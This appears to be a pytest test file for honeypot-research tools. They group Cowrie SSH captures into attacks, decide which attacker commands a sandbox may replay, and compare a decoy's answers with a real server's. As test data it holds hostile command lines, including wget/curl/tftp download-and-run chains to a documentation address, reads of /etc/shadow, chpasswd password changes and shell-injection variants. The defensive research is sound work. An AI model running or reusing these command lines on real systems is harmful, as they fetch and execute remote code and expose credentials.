"""The tools that turn public captures into tests and measurements.

Nothing here runs an attacker's command; the parts that need the Ubuntu
sandbox are not exercised, only the decisions around it.
"""

import asyncio
import gzip
import json
import shutil

import pytest

from tools.real_attacks import corpus, oracle, parity, sessions


def template(*lines):
    return corpus.template(lines)


# -- telling attacks apart ---------------------------------------------------

@pytest.mark.parametrize("one, two", [
    ("wget http://198.51.100.7/a.sh", "wget http://203.0.113.200/a.sh"),
    ('echo "root:hunter2" | chpasswd', 'echo "root:letmein99" | chpasswd'),
    ("/bin/busybox ABCDE", "/bin/busybox QWERT"),
    ("chmod +x /tmp/a8f3kq01", "chmod +x /tmp/zz91mmx0"),
    ("tail -n 5 f", "tail -n 50 f"),
])
def test_two_runs_of_one_script_are_one_attack(one, two):
    assert template(one) == template(two)


@pytest.mark.parametrize("one, two", [
    ("wget http://198.51.100.7/a.sh", "curl http://198.51.100.7/a.sh"), ("uname -a", "uname -r"), ("cat /etc/passwd", "cat /etc/shadow"),
])
def test_different_scripts_are_not(one, two):
    assert template(one) != template(two)


# -- reading the captures ----------------------------------------------------

def event(kind, **more):
    return {"eventid": f"cowrie.{kind}", "timestamp": "2019-12-01T00:00:00Z", **more}


SESSION = {"0123456789ab": [
    event("session.connect", src_ip_identifier="f" * 64, protocol="ssh"),
    event("client.version", ssh_client_version="b'SSH-2.0-Go'"),
    event("login.failed", username="root", password="b'x'"),
    event("login.success", username="root", password="y"),
    event("command.input", message="CMD: uname -a"),
    event("command.input", message="CMD: nosuch"),
    event("command.failed", message="Command not found: nosuch"),
    event("session.file_download", url="http://198.51.100.7/a"),
    event("session.closed", duration=4.5),
]}
QUIET = {"ba9876543210": [event("session.connect", src_ip_identifier="e" * 64), event("session.closed", duration=0.1)]}


@pytest.fixture
def day(tmp_path):
    path = tmp_path / "cyberlab_day.json.gz"
    with gzip.open(path, "wt") as handle:
        handle.write("[" + ",\n".join(json.dumps(s) for s in (SESSION, QUIET)) + "]")
    return path


def test_the_command_corpus_keeps_only_sessions_that_ran_something(day):
    (attack,) = corpus.read_cyberlab(day)
    assert attack.commands == ["uname -a", "nosuch"]
    assert (attack.duration, attack.logins, attack.client) == (4.5, 2, "SSH-2.0-Go")


def test_the_session_set_keeps_every_kind(day, tmp_path):
    assert sessions._one((str(day), 1.0, str(tmp_path / "out.jsonl"))) == 2
    busy, quiet = [json.loads(line) for line in (tmp_path / "out.jsonl").read_text().splitlines()]
    assert busy["failed_logins"] == 1 and [c["success"] for c in busy["credentials"]] == [False, True]
    assert [entry["exit_code"] for entry in busy["transcript"]] == [0, 127]
    assert busy["events"] == [{"event_type": "file_download", "url": "http://198.51.100.7/a"}]
    assert busy["campaign"].startswith("script:") and quiet["campaign"] == "connect only"


def test_a_share_is_the_same_share_every_time(day):
    chosen = [list(sessions._raw_sessions(day, 0.5)) for _ in range(2)]
    assert chosen[0] == chosen[1] and len(chosen[0]) <= 2


# -- what may be run on the reference ----------------------------------------

@pytest.mark.parametrize("line", [
    "uname -a", "cat /etc/passwd | wc -l", "echo $(id -u)", "ls -la /tmp && pwd", 'echo "$(id -u) $((7*6))"', "p=$(ps -u | grep -v 'x' | awk '{ print $2 }');", "# only a remark", "echo 'unclosed", "sh",
    # What is fetched is the sandbox's own file, whoever's address is asked.
    "wget http://198.51.100.7/a", "cd /tmp; wget http://198.51.100.7/a.sh; chmod 777 a.sh; ./a.sh; sh a.sh; rm -f a.sh",
    "curl -s http://198.51.100.7/a | sh", "ping ; sh", "PATH=$PATH:/usr/sbin:/bin; ls", "wget -qO x http://198.51.100.7/a; sh x > /dev/null 2>&1", "tftp -r a.sh -g 198.51.100.7; sh a.sh",
])
def test_harmless_lines_are_compared(line):
    assert oracle.refusal(line) is None


INSTALLED = frozenset("ls echo sh cp".split())


@pytest.mark.parametrize("line, compared", [
    ("system", True), ("Content-Type: text/xml; charset=UTF-8", True), ("/ip cloud print", True), ("LC_ALL=C ~/.dhpcd 2>/dev/null", True),
    ("/tmp/x", True), ("echo id > /tmp/x; /tmp/x", False), ("cp a /tmp/x; /tmp/x", False), ("/etc/init.d/x", False), ("/tmp/../bin/sh", False),
    ("$HOME/x", False), ("./x", False),
])
def test_a_program_that_is_nowhere_can_be_called(line, compared):
    assert (oracle.refusal(line, INSTALLED) is None) is compared


@pytest.mark.parametrize("line", ["while read i; do echo $i; done < /etc/hostname"])
def test_loops_are_compared(line):
    assert oracle.refusal(line) is None


@pytest.mark.parametrize("line", [
    "./a.sh", "/tmp/x", "sh a.sh", "sleep 9 &",
    # Something other than the download could be in the file that runs.
    "echo id > /tmp/foo; PATH=/tmp; foo", "PATH=$PATH:. foo", "PATH= foo; PATH=/bin/../tmp foo",
    "wget http://198.51.100.7/a; echo id > a; sh a", "wget http://198.51.100.7/a; ./b", "echo id | sh; wget http://198.51.100.7/a",
    "curl http://198.51.100.7/a -w id > a; sh a", "wget http://198.51.100.7/a; cp /tmp/b a; ./a", "wget http://198.51.100.7/a; date +id > a; sh a",
    "wget http://198.51.100.7/a; sh <<< id", "wget http://198.51.100.7/a; sh -c id", "wget http://198.51.100.7/a; echo id | tee a; ./a",
    "wget -o a 'http://198.51.100.7/;id'; sh a", "wget -qa a http://198.51.100.7/a; sh a", "curl --trace a http://198.51.100.7/a; sh a",
    "curl -sw id http://198.51.100.7/a | sh", "wget --use-askpass=/tmp/x http://198.51.100.7/a", "wget -e use_askpass=/tmp/x http://198.51.100.7/a",
    "curl http://198.51.100.7/a; echo $(sh a)", "wget https://198.51.100.7/a",
    "echo $(sh x)", "echo `/tmp/x`",
    'echo "$(sh x)"', 'X="`sh x`"', 'echo "a $(echo $(sh x))"', "$(echo ls)", "`echo sh` x", 'cat <(sh x)', "echo $(echo ')' ; sh x)", "echo $((1+$(sh x)))",
    "awk 'BEGIN{system(\"id\")}'", "find / -exec id ;", "echo x > /usr/bin/id", "cat /dev/sda", "a\nb",
])
def test_anything_that_could_start_a_program_of_its_own_is_refused(line):
    assert oracle.refusal(line)


@pytest.mark.parametrize("line, how", [
    ("# wget http://198.51.100.7/a", "syntax"), ("echo 'open", "syntax"), ("X=1", "run"), (">/nowhere/x", "run"), ("ping; sh", "run"),
    ("sh", "run"), ("wget http://198.51.100.7/a", "fetch"), ("echo $(curl http://198.51.100.7/a)", "fetch"),
])
def test_a_line_with_no_command_in_it_is_only_read(line, how):
    assert oracle.refusal(line) is None and oracle.kind(line) == how


# -- judging an answer -------------------------------------------------------

A = oracle.Answer


@pytest.mark.parametrize("real, decoy, verdict", [
    (A("x\n", "", 0), A("x\n", "", 0), "same"),
    (A("pid 12\n", "", 0), A("pid 9917\n", "", 0), "same"),
    (A(f"on {oracle.HOSTNAME}\n", "", 0), A("on web01\n", "", 0), "same"),
    (A("x\n", "", 0), A("y\n", "", 0), "text"),
    (A("x\n", "", 0), A("", "", 0), "silent"),
    (A("", "", 0), A("x\n", "", 0), "noisy"),
    (A("", "no\n", 1), A("", "no\n", 0), "status"),
    (A("", "no\n", 1), A("no\n", "", 1), "stream"),
    (A("--2026-01-01 10:00:00--  http://h/a\nLength: 9 [x]\n     0K .. 100% 9M=0s\n2026-01-01 10:00:00 (9 MB/s) - ‘a’ saved [9/9]\n", "", 0),
     A("--2026-12-30 11:12:13--  http://h/a\nLength: 88 (88K) [y]\n     0K .... 50% 2K\n    50K .. 100% 1K=1s\n2026-12-30 11:12:14 (2.1 KB/s) - ‘a’ saved [88/88]\n", "", 0), "same"),
])
def test_an_answer_is_judged_by_the_worst_thing_wrong_with_it(real, decoy, verdict):
    assert parity.compare(real, decoy, "web01", sandbox_bound=False, streams=True) == verdict


@pytest.mark.parametrize("real, decoy, verdict", [
    # Whatever the decoy says, a sandbox that failed or was silent cannot judge it.
    (A("", "no systemd\n", 1), A("", "no systemd\n", 1), "not comparable"),
    (A("", "", 0), A("", "", 0), "not comparable"),
    (A("up 1 day\n", "", 0), A("up 90 days\n", "", 0), "agrees"),
    (A("up 1 day\n", "", 0), A("", "", 0), "silent"),
])
def test_what_the_sandbox_cannot_know_is_never_counted_as_the_same(real, decoy, verdict):
    assert parity.compare(real, decoy, "web01", sandbox_bound=True, streams=True) == verdict


def test_the_summary_counts_contradictions_not_wording():
    rows = [{"verdict": v, "sessions": n} for v, n in (("same", 90), ("text", 5), ("silent", 5), ("not comparable", 7))]
    summary = parity.summarise(rows)
    assert summary["commands"] == 3 and summary["state_the_sandbox_lacks"] == 1
    assert summary["consistent_with_a_server"] == round(2 / 3, 4)
    assert summary["consistent_weighted_by_sessions"] == 0.95


def test_held_out_lines_are_about_a_third_and_never_change():
    keys = [f"key{n}" for n in range(2000)]
    held = [parity.is_held_out(k) for k in keys]
    assert 0.25 < sum(held) / len(held) < 0.35 and held == [parity.is_held_out(k) for k in keys]


@pytest.mark.skipif(shutil.which("ssh") is None, reason="needs the OpenSSH client")
def test_any_ssh_honeypot_can_be_asked():
    import asyncssh

    class Server(asyncssh.SSHServer):
        def begin_auth(self, username):
            return True

        def password_auth_supported(self):
            return True

        def validate_password(self, username, password):
            return password == "letmein"

    def answer(process):
        if process.command == "say":
            process.stdout.write("out\n")
            process.stderr.write("err\n")
        process.exit(3 if process.command == "say" else 0)

    async def ask():
        server = await asyncssh.listen(
            "127.0.0.1", 0, server_factory=Server, process_factory=answer,
            server_host_keys=[asyncssh.generate_private_key("ssh-ed25519")],
        )
        async with server:
            decoy = parity.SshDecoy("127.0.0.1", server.sockets[0].getsockname()[1], "web01", "letmein")
            return [await decoy.run(line) for line in ("say", "--silent")], decoy.dropped

    (said, silent), dropped = asyncio.run(ask())
    assert (said.stdout, said.stderr, said.status) == ("out\n", "err\n", 3)
    # Silent, and a line that looks like an option to ssh: neither is a fault.
    assert (silent.text, silent.status, dropped) == ("", 0, [])
